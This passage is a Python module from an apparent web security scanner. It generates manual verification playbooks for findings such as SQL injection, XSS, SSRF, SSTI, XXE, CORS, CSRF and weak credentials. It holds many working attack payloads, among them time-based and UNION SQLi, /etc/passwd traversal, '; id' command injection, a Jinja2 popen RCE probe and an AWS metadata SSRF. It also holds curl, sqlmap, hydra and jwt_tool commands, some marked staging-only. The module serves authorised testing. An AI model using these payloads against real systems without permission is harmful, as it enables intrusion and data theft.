"""Category-specific manual verification playbooks with payloads and CLI examples."""

from __future__ import annotations

from dataclasses import dataclass
from typing import Any
from urllib.parse import parse_qs, urlencode, urlparse, urlunparse

# (title, payload, expect) — why/if_not подставляются из PROBE_META или дефолтов
Probe = tuple[str, str, str]

MAX_PLAYBOOK_STEPS = 20

from app.knowledge.manual_probe_meta import (
    DEFAULT_PROBE_IF_NOT,
    DEFAULT_PROBE_WHY,
    PROBE_META,
)
@dataclass
class PlaybookCtx:
    finding: dict[str, Any]
    ev: dict[str, Any]
    url: str
    method: str
    param: str
    payload: str
    path: str
    status: Any
    timing_ms: Any
    confirmed: Any
    anomalies: list[dict]
    anomaly_types: set[str]

    @property
    def category(self) -> str:
        return str(self.finding.get("category") or "").lower()

    @property
    def blob(self) -> str:
        return " ".join(
            [
                self.category,
                str(self.finding.get("title") or ""),
                str(self.finding.get("description") or ""),
            ]
        ).lower()

    @property
    def inject_where(self) -> str:
        if self.url and self.param:
            return f"{self.method} параметр `{self.param}` на {self.url}"
        if self.url:
            return f"{self.method} {self.url}"
        return self.path or "endpoint"


def _inject_url(url: str, param: str, value: str, method: str = "GET") -> str:
    parsed = urlparse(url)
    if method.upper() == "GET":
        qs = {k: v[0] if isinstance(v, list) else v for k, v in parse_qs(parsed.query).items()}
        qs[param] = value
        return urlunparse(parsed._replace(query=urlencode(qs)))
    return url


def _request_line(method: str, url: str, param: str, value: str) -> str:
    m = (method or "GET").upper()
    if m == "GET":
        return f"curl -sS -D - -o /tmp/body.txt \"{_inject_url(url, param, value, m)}\""
    return f"curl -sS -X {m} \"{url}\" -d \"{param}={value[:200]}\""


def _curl_get(url: str, *, extra: str = "") -> str:
    return f"curl -sS -D - -o /tmp/body.txt {extra}\"{url}\"".replace(' ""', " ")


def _curl_origin(url: str, origin: str) -> str:
    return _curl_get(url, extra=f'-H "Origin: {origin}" ')


def _is_staging_step(title: str, command: str | None) -> bool:
    blob = f"{title} {command or ''}".lower()
    return any(
        k in blob
        for k in (
            "sqlmap",
            "hydra",
            "git-dumper",
            "rce probe",
            "staging",
            "waitfor",
            "$where",
            "union:",
            "dalfox",
        )
    )


def step(
    *,
    title: str,
    inject_where: str,
    payload: str | None = None,
    expect: str,
    command: str | None = None,
    why: str | None = None,
    if_not_confirmed: str | None = None,
    staging_only: bool | None = None,
) -> dict[str, Any]:
    row: dict[str, Any] = {"title": title, "inject_where": inject_where, "expect": expect}
    if payload is not None:
        row["payload"] = payload
    if command:
        row["command"] = command
    if why:
        row["why"] = why
    if if_not_confirmed:
        row["if_not_confirmed"] = if_not_confirmed
    if staging_only is None:
        staging_only = _is_staging_step(title, command)
    if staging_only:
        row["staging_only"] = True
    return row


def _probe_meta(ctx: PlaybookCtx, title: str) -> tuple[str, str]:
    keys = [ctx.category]
    attack = str(ctx.ev.get("attack_type") or "").lower()
    if attack:
        keys.append(attack)
    if attack == "secrets_path":
        keys.append("env-exposure")
    for key in keys:
        cat_meta = PROBE_META.get(key)
        if cat_meta and title in cat_meta:
            return cat_meta[title]
    return DEFAULT_PROBE_WHY, DEFAULT_PROBE_IF_NOT


def _probe_steps(ctx: PlaybookCtx, probes: list[Probe], *, skip_first_if_matches: bool = True) -> list[dict]:
    out: list[dict[str, Any]] = []
    for title, payload, expect in probes:
        if skip_first_if_matches and payload == ctx.payload:
            continue
        why, if_not = _probe_meta(ctx, title)
        out.append(
            step(
                title=title,
                inject_where=ctx.inject_where,
                payload=payload,
                expect=expect,
                why=why,
                if_not_confirmed=if_not,
                command=_request_line(ctx.method, ctx.url, ctx.param, payload) if ctx.url and ctx.param else None,
            )
        )
    return out


def _param_probes(ctx: PlaybookCtx, probes: list[Probe], tool_cmd: str | None = None) -> list[dict[str, Any]]:
    if not (ctx.url and ctx.param):
        return []
    out = _probe_steps(ctx, probes, skip_first_if_matches=False)
    if tool_cmd:
        out.append(
            step(
                title="Автоматизация (staging)",
                inject_where=f"CLI, параметр `{ctx.param}`",
                expect="Подтвердите находку инструментом и зафиксируйте impact в отчёте.",
                command=tool_cmd,
            )
        )
    return out


# --- Injection playbooks (fuzz categories) ---

_SQLI_PROBES: list[Probe] = [
    ("Error-based: сломать кавычку", "'", "HTTP 500 или SQL-ошибка в теле (syntax, mysql, postgresql, sqlite)."),
    (
        "Time-based: SLEEP(5)",
        "1' AND SLEEP(5)-- -",
        "Ответ ~5 с позже baseline; с id=1 задержка исчезает — выполнение SQL на сервере.",
    ),
    ("Boolean true", "1' AND '1'='1", "Сравните с false: разный размер/контент ответа."),
    ("Boolean false", "1' AND '1'='2", "Должен отличаться от шага с AND '1'='1."),
    (
        "Union: версия СУБД (staging)",
        "' UNION SELECT 1,@@version,3-- -",
        "В ответе строка версии MySQL; для PostgreSQL: UNION SELECT NULL,version(),NULL--.",
    ),
]

_XSS_PROBES: list[Probe] = [
    ("Reflected: script tag", "<script>alert(1)</script>", "Payload отражается без экранирования; alert в браузере."),
    ("Reflected: img onerror", "\"><img src=x onerror=alert(1)>", "Срабатывает onerror при отражении в HTML-атрибуте."),
    ("Reflected: svg onload", "\"><svg/onload=alert(1)>", "Альтернатива script-тегу при фильтрации <script>."),
    ("DOM: hash/fragment", "#<img src=x onerror=alert(1)>", "Проверьте location.hash в DevTools — DOM XSS без серверного отражения."),
]

_LFI_PROBES: list[Probe] = [
    ("Unix passwd", "../../../etc/passwd", "В теле root:x:0:0 или строки /bin/bash."),
    ("Windows win.ini", "..\\..\\..\\windows\\win.ini", "Секции [fonts] / [extensions] в ответе."),
    ("PHP filter (исходник)", "php://filter/convert.base64-encode/resource=index.php", "Base64 исходника PHP в ответе."),
    ("Double encoding", "....//....//etc/passwd", "Обход простых фильтров ../."),
]

_PATH_TRAVERSAL_PROBES: list[Probe] = [
    ("Классический ../", "../../../etc/passwd", "Содержимое /etc/passwd или ошибка доступа к файлу."),
    ("URL-encoded", "..%2f..%2f..%2fetc%2fpasswd", "Обход фильтра без декодирования."),
    ("Null byte (legacy)", "../../../etc/passwd%00.jpg", "Обрезание расширения на старых стеках."),
]

_CMD_PROBES: list[Probe] = [
    ("Semicolon", "; id", "В ответе uid= / gid= (Linux) или whoami output."),
    ("Pipe", "| whoami", "Имя пользователя ОС в теле ответа."),
    ("Backticks", "`id`", "Вывод команды id в ответе."),
    ("Subshell", "$(whoami)", "Альтернативный синтаксис subshell."),
]

_SSRF_PROBES: list[Probe] = [
    ("Localhost", "http://127.0.0.1/", "Сервер делает запрос к себе; отличие от внешнего URL."),
    ("AWS metadata", "http://169.254.169.254/latest/meta-data/", "IMDS ответ (только в облаке AWS)."),
    ("Internal Redis", "http://127.0.0.1:6379/", "ERR wrong number of arguments или banner Redis."),
    ("DNS rebinding hint", "http://spoofed.burpcollaborator.net/", "OOB/DNS callback при blind SSRF."),
]

_SSTI_PROBES: list[Probe] = [
    ("Jinja2/Twig", "{{7*7}}", "В ответе 49 вместо {{7*7}}."),
    ("EL expression", "${7*7}", "49 в ответе (Java EL / Freemarker)."),
    ("ERB", "#{7*7}", "49 в ответе (Ruby)."),
    ("RCE probe (staging)", "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}", "Только staging: вывод id при уязвимом Jinja2."),
]

_OPEN_REDIRECT_PROBES: list[Probe] = [
    ("Absolute URL", "https://evil.example/", "HTTP 302/301 Location: https://evil.example/"),
    ("Protocol-relative", "//evil.example/", "Location начинается с //evil.example"),
    ("Encoded", "https%3A%2F%2Fevil.example%2F", "Редирект после URL-decode."),
]

_NOSQL_PROBES: list[Probe] = [
    ('Mongo $gt', '{"$gt": ""}', "Обход проверки пароля / логин без пароля."),
    ('Mongo $ne', '{"$ne": null}', "Аутентификация с произвольным паролем."),
    ('$where (staging)', '{"$where": "1==1"}', "Ошибка или успешный вход; опасно на prod."),
]

_XXE_PROBES: list[Probe] = [
    (
        "External entity",
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
        "Содержимое /etc/passwd в ответе XML.",
    ),
    (
        "Parameter entity",
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd">%xxe;]><foo>1</foo>',
        "Blind/ошибка парсера с путём к файлу.",
    ),
]

_HEADER_PROBES: list[Probe] = [
    ("CRLF injection", "test%0d%0aX-Injected: true", "Заголовок X-Injected в ответе или split response."),
    ("Host override", "evil.example\r\nX-Forwarded-Host: evil.example", "Отражение Host в ссылках/редиректах."),
]

_PP_PROBES: list[Probe] = [
    ("JSON __proto__", '{"__proto__":{"polluted":true}}', "После запроса Object.polluted === true в JS контексте."),
    ("constructor", '{"constructor":{"prototype":{"polluted":true}}}', "Альтернативный gadget prototype pollution."),
]


_SQLI_DB_VARIANTS: list[tuple[str, str, str]] = [
    (
        "MySQL: time-based",
        "1' AND SLEEP(5)-- -",
        "Задержка ~5 с. UNION: `' UNION SELECT 1,@@version,3-- -`",
    ),
    (
        "PostgreSQL: time-based",
        "1'; SELECT pg_sleep(5)--",
        "Задержка ~5 с. UNION: `' UNION SELECT NULL,version(),NULL--`",
    ),
    (
        "MSSQL: time-based",
        "1'; WAITFOR DELAY '00:00:05'--",
        "Задержка ~5 с. Нужны stacked queries. UNION: `UNION SELECT @@version,NULL--`",
    ),
    (
        "SQLite: тяжёлый запрос",
        "1' AND randomblob(100000000)--",
        "Нет SLEEP — рост времени от randomblob. Ограниченный UNION.",
    ),
]


def playbook_sqli(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    steps = _param_probes(ctx, _SQLI_PROBES)
    if ctx.url and ctx.param:
        for title, payload, expect in _SQLI_DB_VARIANTS:
            why, if_not = _probe_meta(ctx, title)
            steps.append(
                step(
                    title=title,
                    inject_where=ctx.inject_where,
                    payload=payload,
                    expect=expect,
                    why=why,
                    if_not_confirmed=if_not,
                    staging_only=True,
                    command=_request_line(ctx.method, ctx.url, ctx.param, payload),
                )
            )
        sample = _inject_url(ctx.url, ctx.param, "1", ctx.method)
        steps.append(
            step(
                title="sqlmap (staging / с разрешением)",
                inject_where=f"CLI `-p {ctx.param}`",
                expect="Подтверждение SQLi и извлечение БД/таблиц. Не на prod без согласования.",
                why="Автоматизирует перебор техник SQLi и извлечение схемы БД после ручного сигнала.",
                if_not_confirmed="sqlmap не находит SQLi → снижайте severity; возможен FP от timing/WAF.",
                command=(
                    f'sqlmap -u "{sample}" -p {ctx.param} '
                    "--technique=BEUSTQ --time-sec=5 --batch --level=2 --risk=1"
                ),
            )
        )
    return steps


def playbook_xss(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    steps = _param_probes(ctx, _XSS_PROBES)
    if ctx.url and ctx.param:
        sample = _inject_url(ctx.url, ctx.param, "<script>alert(1)</script>", ctx.method)
        steps.append(
            step(
                title="dalfox (staging)",
                inject_where=f"CLI `-p {ctx.param}`",
                expect="Поиск reflected/DOM XSS, blind payloads, PoC в отчёт.",
                command=f'dalfox url "{sample}" --silence --format json',
            )
        )
    return steps


def playbook_lfi(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    return _param_probes(ctx, _LFI_PROBES)


def playbook_path_traversal(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    return _param_probes(ctx, _PATH_TRAVERSAL_PROBES)


def playbook_command_injection(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    return _param_probes(ctx, _CMD_PROBES)


def playbook_ssrf(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    return _param_probes(ctx, _SSRF_PROBES)


def playbook_ssti(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    return _param_probes(ctx, _SSTI_PROBES)


def playbook_open_redirect(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    return _param_probes(ctx, _OPEN_REDIRECT_PROBES)


def playbook_nosql_injection(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    return _param_probes(ctx, _NOSQL_PROBES)


def playbook_xxe(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    steps = _param_probes(ctx, _XXE_PROBES)
    if ctx.url:
        steps.append(
            step(
                title="POST XML body (если параметр в body)",
                inject_where=f"POST {ctx.url} Content-Type: application/xml",
                payload=_XXE_PROBES[0][1],
                expect="Файл или OOB через external entity.",
                command=f"curl -sS -X POST \"{ctx.url}\" -H \"Content-Type: application/xml\" -d @xxe.xml",
            )
        )
    return steps


def playbook_header_injection(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    return _param_probes(ctx, _HEADER_PROBES)


def playbook_prototype_pollution(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    return _param_probes(ctx, _PP_PROBES)


# --- Non-fuzz / config / exposure playbooks ---

def playbook_secrets(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    probe_url = ctx.url or ctx.path
    if not probe_url:
        return []
    path_l = (ctx.path or probe_url).lower()
    steps = [
        step(
            title="Подтвердить утечку содержимого",
            inject_where=f"GET {probe_url}",
            expect=(
                "Ответ не SPA-shell и не копия главной. Для .env — KEY=VALUE; "
                "для backup — дамп/SQL; для .git — ref: refs/heads."
            ),
            command=_curl_get(probe_url),
        ),
        step(
            title="Поиск секретов в ответе",
            inject_where=f"grep по телу ответа {probe_url}",
            expect="DB_PASSWORD, API_KEY, AWS_, PRIVATE KEY, connection string.",
            command=f"curl -sS \"{probe_url}\" | grep -iE 'password|secret|api[_-]?key|token|private'",
        ),
    ]
    if ".env" in path_l:
        steps.append(
            step(
                title="Проверить доступность соседних путей",
                inject_where="Тот же хост",
                expect=".env.local, .env.production, config.php, wp-config.php — часто рядом.",
                command=_curl_get(probe_url.rsplit("/", 1)[0] + "/.env.local"),
            )
        )
    if ".git" in path_l:
        steps.append(
            step(
                title="git-dumper (staging)",
                inject_where="Корень .git",
                expect="Восстановление репозитория из exposed .git.",
                command=f"git-dumper \"{probe_url}\" ./dumped-repo",
            )
        )
    match_preview = ctx.ev.get("match_preview") or ctx.ev.get("secret_preview")
    if match_preview:
        steps.append(
            step(
                title="Найденный фрагмент секрета",
                inject_where="Ответ сканера",
                payload=str(match_preview)[:120],
                expect="Ротируйте ключ, удалите из кода/ответа, проверьте git history.",
            )
        )
    return steps


def playbook_path_discovery(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    hits = ctx.ev.get("hits") or []
    base = ctx.url or ctx.path
    steps: list[dict[str, Any]] = []
    if hits:
        for hit in hits[:4]:
            p = hit.get("path") if isinstance(hit, dict) else str(hit)
            if not p:
                continue
            steps.append(
                step(
                    title=f"Проверить путь {p}",
                    inject_where=f"GET {base}{p}" if base and not str(p).startswith("http") else f"GET {p}",
                    expect="HTTP 200/301/403 с осмысленным контентом (не generic 404 page).",
                    command=_curl_get(f"{base.rstrip('/')}{p}" if base else str(p)),
                )
            )
    if base:
        steps.append(
            step(
                title="ffuf (расширенный перебор, staging)",
                inject_where=base,
                expect="Новые admin/backup/config пути; сравните размер и title с 404.",
                command=f'ffuf -u "{base}/FUZZ" -w /path/to/wordlist.txt -mc 200,301,302,403 -fs 0',
            )
        )
    return steps


def playbook_cors(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    if not ctx.url:
        return []
    acao = ctx.ev.get("acao") or "Access-Control-Allow-Origin"
    return [
        step(
            title="Запрос с чужим Origin",
            inject_where=f"GET/OPTIONS {ctx.url}",
            expect=f"ACAO отражает evil origin или * с credentials — утечка JSON жертве.",
            command=_curl_origin(ctx.url, "https://evil.webaudit.local"),
        ),
        step(
            title="PoC в браузере (staging)",
            inject_where="HTML на evil.webaudit.local",
            payload='fetch("URL",{credentials:"include"}).then(r=>r.text()).then(alert)',
            expect="Данные API видны с чужого origin при залогиненной жертве.",
            command=(
                f"curl -sS -X OPTIONS \"{ctx.url}\" "
                '-H "Origin: https://evil.webaudit.local" '
                '-H "Access-Control-Request-Method: GET" -D -'
            ),
        ),
        step(
            title="Зафиксировать заголовки",
            inject_where="Ответ сервера",
            expect=f"Сканер: {acao}; ACAC=true опасно с отражённым origin.",
        ),
    ]


def playbook_csrf(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    form_url = ctx.url or ctx.ev.get("action") or ""
    method = ctx.ev.get("method") or ctx.method or "POST"
    return [
        step(
            title="Отправить без CSRF-токена",
            inject_where=f"{method} {form_url}",
            expect="Запрос принят (200/302) без synchronizer token / SameSite защиты.",
            command=f"curl -sS -X {method} \"{form_url}\" -d \"test=1\" -D -",
        ),
        step(
            title="HTML PoC (staging)",
            inject_where="Вредоносная страница",
            payload=f'<form action="{form_url}" method="{method}"><input name="x" value="1"><input type=submit></form><script>document.forms[0].submit()</script>',
            expect="Действие выполняется от имени залогиненной жертвы в другой вкладке.",
        ),
    ]


def playbook_jwt(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    alg = str(ctx.ev.get("alg") or ctx.ev.get("header", {}).get("alg", ""))
    steps = [
        step(
            title="Декодировать JWT",
            inject_where="jwt.io или CLI",
            expect="Проверьте alg, exp, роли; alg=none — критично.",
            command="python -c \"import sys,base64,json; p=sys.argv[1].split('.'); print(json.loads(base64.urlsafe_b64decode(p[0]+'=='))); print(json.loads(base64.urlsafe_b64decode(p[1]+'==')))\" 'TOKEN'",
        ),
    ]
    if alg.lower() in ("hs256", "hs384", "hs512", ""):
        steps.append(
            step(
                title="jwt_tool: брут secret (offline)",
                inject_where="Локально, с разрешением",
                expect="Слабый HMAC secret → подделка токена.",
                command="jwt_tool TOKEN -C -d /path/to/wordlist.txt",
            )
        )
    if alg.lower() in ("none", ""):
        steps.append(
            step(
                title="jwt_tool: alg none",
                inject_where="Подпись убрана",
                expect="Сервер принимает токен без подписи.",
                command="jwt_tool TOKEN -X a",
            )
        )
    return steps


def playbook_idor(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    other_id = ctx.ev.get("other_id") or ctx.ev.get("test_id") or "2"
    return [
        step(
            title="Два аккаунта: свой vs чужой ID",
            inject_where=ctx.url or "API object URL",
            expect="Ответ с чужим ID содержит чужие данные без 403.",
            command=_curl_get(ctx.url) if ctx.url else None,
        ),
        step(
            title="Подставить соседний ID",
            inject_where=ctx.inject_where,
            payload=str(other_id),
            expect="Сравните JSON/HTML с вашим object_id; утечка PII = подтверждение.",
        ),
        step(
            title="UUID vs sequential",
            inject_where="Дизайн API",
            expect="Предсказуемые integer ID упрощают перебор; проверьте id-1, id+1.",
        ),
    ]


def playbook_graphql(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    if not ctx.url:
        return []
    intro_query = '{"query":"{ __schema { types { name } } }"}'
    return [
        step(
            title="Introspection",
            inject_where=f"POST {ctx.url}",
            payload=intro_query,
            expect="__schema.types в JSON — схема раскрыта.",
            command=f"curl -sS -X POST \"{ctx.url}\" -H \"Content-Type: application/json\" -d '{intro_query}'",
        ),
        step(
            title="Batching",
            inject_where=f"POST {ctx.url}",
            payload='[{"query":"{__typename}"},{"query":"{__typename}"}]',
            expect="Массив ответов — обход rate limit / auth.",
        ),
        step(
            title="GraphQL depth DoS (осторожно)",
            inject_where="Вложенные поля",
            expect="Глубокий query без cost limit — DoS; только staging.",
        ),
    ]


def playbook_credentials(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    user = ctx.ev.get("username") or "admin"
    pwd = ctx.ev.get("password") or "admin"
    form_url = ctx.url or ""
    return [
        step(
            title="Повторить успешный вход",
            inject_where=f"POST {form_url}",
            payload=f"{user}:{pwd}",
            expect="302/Set-Cookie сессии; доступ к кабинету/admin.",
            command=f"curl -sS -X POST \"{form_url}\" -d \"username={user}&password={pwd}\" -D - -c cookies.txt",
        ),
        step(
            title="Сменить пароль после теста",
            inject_where="Аккаунт",
            expect="Если это реальный дефолт — немедленно сменить и включить MFA.",
        ),
        step(
            title="hydra (staging, с разрешением)",
            inject_where=form_url,
            expect="Массовый перебор; только на тестовом стенде.",
            command=f"hydra -L users.txt -P passwords.txt {urlparse(form_url).netloc} http-post-form \"/login:user=^USER^&pass=^PASS^:F=invalid\"",
        ),
    ]


def playbook_credential_test(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    return [
        step(
            title="Проверить rate limit",
            inject_where=ctx.url or "форма входа",
            expect="10+ быстрых попыток — 429/captcha/block; иначе риск brute force.",
            command=f"for i in $(seq 1 15); do curl -sS -o /dev/null -w \"%{{http_code}}\\n\" -X POST \"{ctx.url}\" -d \"user=x&pass=$i\"; done",
        ),
        step(
            title="Сравнить ответы user exists vs not",
            inject_where="Разные логины",
            expect="Одинаковые сообщения об ошибке — нет username enumeration.",
        ),
    ]


def playbook_file_upload(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    return [
        step(
            title="Двойное расширение",
            inject_where=ctx.url or "upload endpoint",
            payload="shell.php.jpg",
            expect="Файл сохранён и исполняется как PHP при прямом URL.",
        ),
        step(
            title="MIME mismatch",
            inject_where="multipart upload",
            payload="Content-Type: image/png, body: <?php phpinfo(); ?>",
            expect="Сервер доверяет MIME, не magic bytes.",
        ),
        step(
            title="Доступ к загруженному файлу",
            inject_where="URL из ответа upload",
            expect="GET возвращает webshell или phpinfo.",
        ),
    ]


def playbook_security_headers(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    header = ctx.ev.get("header") or "security headers"
    base = ctx.url or ""
    return [
        step(
            title=f"Проверить заголовок: {header}",
            inject_where=f"GET {base}",
            expect="Отсутствует или слабое значение — риск XSS/clickjacking/MIME sniff.",
            command=_curl_get(base) if base else None,
        ),
        step(
            title="Рекомендуемый набор",
            inject_where="Ответ сервера",
            expect="HSTS, X-Content-Type-Options: nosniff, CSP, X-Frame-Options/frame-ancestors.",
        ),
    ]


def playbook_insecure_cookie(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    preview = ctx.ev.get("cookie_preview") or ""
    missing = ctx.ev.get("missing") or "HttpOnly/Secure/SameSite"
    return [
        step(
            title="Атрибуты session cookie",
            inject_where=ctx.url or "Set-Cookie",
            expect=f"Отсутствуют: {missing}. HttpOnly защищает от XSS theft.",
            command=_curl_get(ctx.url) if ctx.url else None,
        ),
        step(
            title="Кража через XSS (сценарий)",
            inject_where="При наличии XSS",
            payload="document.cookie",
            expect=f"Без HttpOnly cookie читается JS: {preview[:80]}…",
        ),
    ]


def playbook_cache(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    return [
        step(
            title="Два разных аккаунта",
            inject_where=ctx.url or "приватный URL",
            expect="User B не видит персональный ответ User A из CDN/cache.",
            command="GET с Cookie user_a, затем с Cookie user_b — сравнить тела.",
        ),
        step(
            title="Cache-Control / Vary",
            inject_where="Заголовки ответа",
            expect="private/no-store для персональных данных; Vary: Cookie при необходимости.",
            command=_curl_get(ctx.url) if ctx.url else None,
        ),
    ]


def playbook_open_redirect_policy(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    loc = ctx.ev.get("location") or ""
    test_url = ctx.url or ""
    return [
        step(
            title="Повторить редирект",
            inject_where=f"GET {test_url}",
            expect=f"Location указывает на внешний домен: {loc[:120]}",
            command=f"curl -sS -D - -o /dev/null \"{test_url}\"",
        ),
        step(
            title="Параметры redirect",
            inject_where="login/logout URL",
            payload="?next=https://evil.example/",
            expect="Whitelist отсутствует — фишинг с вашего домена.",
        ),
    ]


def playbook_clickjacking(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    return [
        step(
            title="iframe PoC",
            inject_where=ctx.url or "главная",
            payload=f'<iframe src="{ctx.url}" style="opacity:0.5"></iframe>',
            expect="Страница загружается во frame — нет X-Frame-Options/CSP frame-ancestors.",
        ),
        step(
            title="Заголовки",
            inject_where="Ответ",
            expect="Добавить X-Frame-Options: DENY или CSP frame-ancestors 'self'.",
            command=_curl_get(ctx.url) if ctx.url else None,
        ),
    ]


def playbook_admin_panel(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    return [
        step(
            title="Доступ без auth",
            inject_where=ctx.url or ctx.path,
            expect="Панель admin/phpmyadmin без VPN/IP allowlist.",
            command=_curl_get(ctx.url or ctx.path),
        ),
        step(
            title="Дефолтные креды панели",
            inject_where="Форма входа",
            payload="admin / (пустой) или root",
            expect="Сменить пароль, закрыть от интернета.",
        ),
    ]


def playbook_database_exposure(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    return playbook_admin_panel(ctx)


def playbook_username_enum(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    return [
        step(
            title="Существующий vs несуществующий user",
            inject_where=ctx.url or "login",
            expect="Разный текст ошибки, время ответа или HTTP код.",
        ),
        step(
            title="Список пользователей",
            inject_where="Ответ",
            expect="Не раскрывать valid emails в registration/forgot password.",
        ),
    ]


def playbook_auth_bypass(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    return [
        step(
            title="Повтор обхода",
            inject_where=ctx.url or "защищённый endpoint",
            expect="Доступ без валидной сессии/роли.",
            command=_curl_get(ctx.url) if ctx.url else None,
        ),
        step(
            title="Параметры обхода",
            inject_where="query/body",
            payload="?admin=true / role=admin / X-Original-URL",
            expect="Сервер не должен доверять клиентским флагам роли.",
        ),
    ]


def playbook_subdomain_takeover(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    host = urlparse(ctx.url).netloc if ctx.url else ""
    return [
        step(
            title="DNS CNAME",
            inject_where=host,
            expect="CNAME на непривязанный SaaS (GitHub Pages, Heroku, S3).",
            command=f"dig CNAME {host} +short",
        ),
        step(
            title="Захват на платформе",
            inject_where="Панель SaaS",
            expect="Создать проект с именем из CNAME — контент на поддомене жертвы.",
        ),
    ]


def playbook_generic(ctx: PlaybookCtx) -> list[dict[str, Any]]:
    repro = ctx.finding.get("reproduction_steps") or []
    steps: list[dict[str, Any]] = []
    for i, line in enumerate(repro[:5], start=1):
        steps.append(
            step(
                title=f"Шаг {i}",
                inject_where=str(line),
                expect="Сравните с baseline; зафиксируйте отличие скриншотом/ответом.",
                command=str(line) if str(line).upper().startswith(("GET ", "POST ", "CURL ")) else None,
            )
        )
    if ctx.url and not steps:
        steps.append(
            step(
                title="Повторить запрос",
                inject_where=ctx.inject_where,
                expect="Подтвердите находку вручную и оцените business impact.",
                command=_curl_get(ctx.url),
            )
        )
    return steps


PLAYBOOKS: dict[str, Any] = {
    "sqli": playbook_sqli,
    "xss": playbook_xss,
    "lfi": playbook_lfi,
    "path_traversal": playbook_path_traversal,
    "command_injection": playbook_command_injection,
    "ssrf": playbook_ssrf,
    "ssti": playbook_ssti,
    "open_redirect": playbook_open_redirect,
    "nosql_injection": playbook_nosql_injection,
    "xxe": playbook_xxe,
    "header_injection": playbook_header_injection,
    "prototype_pollution": playbook_prototype_pollution,
    "env-exposure": playbook_secrets,
    "hardcoded-secret": playbook_secrets,
    "secrets_path": playbook_secrets,
    "content_secret": playbook_secrets,
    "path-discovery": playbook_path_discovery,
    "directory_discovery": playbook_path_discovery,
    "cors": playbook_cors,
    "csrf": playbook_csrf,
    "jwt": playbook_jwt,
    "idor": playbook_idor,
    "graphql_abuse": playbook_graphql,
    "weak-credentials": playbook_credentials,
    "credential-test": playbook_credential_test,
    "file-upload": playbook_file_upload,
    "security-headers": playbook_security_headers,
    "insecure-cookie": playbook_insecure_cookie,
    "cache-misconfiguration": playbook_cache,
    "clickjacking": playbook_clickjacking,
    "admin-panel": playbook_admin_panel,
    "database-exposure": playbook_database_exposure,
    "username-enum": playbook_username_enum,
    "auth-bypass": playbook_auth_bypass,
    "subdomain-takeover": playbook_subdomain_takeover,
}

_CATEGORY_KEYWORDS: list[tuple[str, tuple[str, ...]]] = [
    ("sqli", ("sql injection", "sqli", "sql")),
    ("xss", ("xss", "cross-site scripting", "dom xss")),
    ("lfi", ("lfi", "local file")),
    ("path_traversal", ("path traversal", "directory traversal", "lfi")),
    ("command_injection", ("command injection", "rce", "os command")),
    ("ssrf", ("ssrf", "server-side request")),
    ("ssti", ("ssti", "template injection")),
    ("open_redirect", ("open redirect", "redirect")),
    ("nosql_injection", ("nosql", "mongodb")),
    ("xxe", ("xxe", "xml external")),
    ("secrets", ("env-exposure", ".env", "hardcoded-secret", "secret")),
    ("cors", ("cors",)),
    ("csrf", ("csrf",)),
    ("jwt", ("jwt", "json web token")),
    ("idor", ("idor", "bola", "access control")),
    ("graphql_abuse", ("graphql",)),
    ("weak-credentials", ("weak-credentials", "default credentials")),
    ("file-upload", ("file-upload", "upload")),
    ("cache-misconfiguration", ("cache",)),
]

SUMMARY_BY_CATEGORY: dict[str, str] = {
    "sqli": "SQLi: error (`'`), time (SLEEP), boolean, UNION, sqlmap на staging.",
    "xss": "XSS: reflected payloads, DOM hash, dalfox.",
    "lfi": "LFI: /etc/passwd, php filter, double encoding.",
    "path_traversal": "Path traversal: ../, encoding, null byte.",
    "command_injection": "RCE: ; id, | whoami, backticks — вывод ОС в ответе.",
    "ssrf": "SSRF: localhost, metadata, internal ports.",
    "ssti": "SSTI: {{7*7}} → 49, затем RCE probe на staging.",
    "open_redirect": "Redirect: evil URL в Location.",
    "nosql_injection": "NoSQL: $gt, $ne, $where.",
    "xxe": "XXE: external entity file:///etc/passwd.",
    "env-exposure": "Утечка: curl, grep секретов, соседние пути.",
    "hardcoded-secret": "Секрет в ответе: ротация ключа, gitleaks.",
    "path-discovery": "Пути: проверить hits, ffuf.",
    "cors": "CORS: Origin evil, fetch PoC.",
    "csrf": "CSRF: POST без токена, HTML form PoC.",
    "jwt": "JWT: decode, jwt_tool none/bruteforce.",
    "idor": "IDOR: два аккаунта, чужой object ID.",
    "graphql_abuse": "GraphQL: introspection, batching.",
    "weak-credentials": "Креды: повтор входа, смена пароля, hydra staging.",
    "file-upload": "Upload: double ext, MIME bypass, доступ к файлу.",
    "security-headers": "Headers: curl -I, HSTS/CSP/XFO.",
    "cache-misconfiguration": "Cache: два аккаунта, Cache-Control.",
    "clickjacking": "Clickjacking: iframe PoC.",
}


def resolve_playbook_key(finding: dict[str, Any], ev: dict[str, Any]) -> str | None:
